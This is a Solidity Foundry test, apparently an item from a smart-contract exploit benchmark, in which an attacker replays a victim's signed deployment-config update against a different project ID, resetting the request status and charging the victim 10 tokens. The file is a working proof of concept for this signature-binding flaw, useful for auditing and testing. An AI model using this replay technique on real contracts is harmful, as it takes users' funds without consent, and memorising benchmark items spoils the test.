// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "forge-std/Test.sol";

contract Exploit_112_L03_r2 is ExhibitHarness {
    address internal xAlice;
    address internal xBob;
    address internal xWorker;
    bytes32 internal xProjA;
    bytes32 internal xProjB;
    bytes32 internal xReqA;
    bytes internal xSig;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        xAlice = vm.addr(0xA11CE);
        xBob = address(0xB0B);
        xWorker = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);

        _victim(xAlice);
        _attacker(xBob);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setup();
        _attack();
    }

    function _setup() private {
        mockToken.mint(xAlice, 1000e18);
        vm.prank(xAlice);
        mockToken.approve(address(blueprint), type(uint256).max);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 10e18);

        xProjA = bytes32("projA");
        vm.prank(xAlice);
        xReqA = blueprint.createAgentWithToken(
            xProjA, "proposal", address(0), "server", address(mockToken)
        );

        vm.prank(xWorker);
        blueprint.submitDeploymentRequest(xProjA, xReqA);

        vm.prank(xWorker);
        blueprint.submitProofOfDeployment(xProjA, xReqA, "proof");

        vm.prank(xAlice);
        xProjB = blueprint.createProjectID();

        bytes32 digest = blueprint.getRequestDeploymentDigest(
            xProjA, "updatedConfig", "app.crestal.network"
        );
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        xSig = abi.encodePacked(r, s, v);
    }

    function _attack() private {
        uint256 beforeBal = mockToken.balanceOf(xAlice);

        vm.prank(xBob);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), xProjB, xReqA, "updatedConfig", xSig
        );

        (bool ok, bytes memory ret) = address(blueprint).staticcall(
            abi.encodeWithSignature("requestDeploymentStatus(bytes32)", xReqA)
        );
        require(ok, "status read failed");
        (uint8 st, ) = abi.decode(ret, (uint8, address));
        assertEq(st, 2, "status not reset to Pickup");

        assertEq(mockToken.balanceOf(xAlice), beforeBal - 10e18, "victim not charged");
    }
}
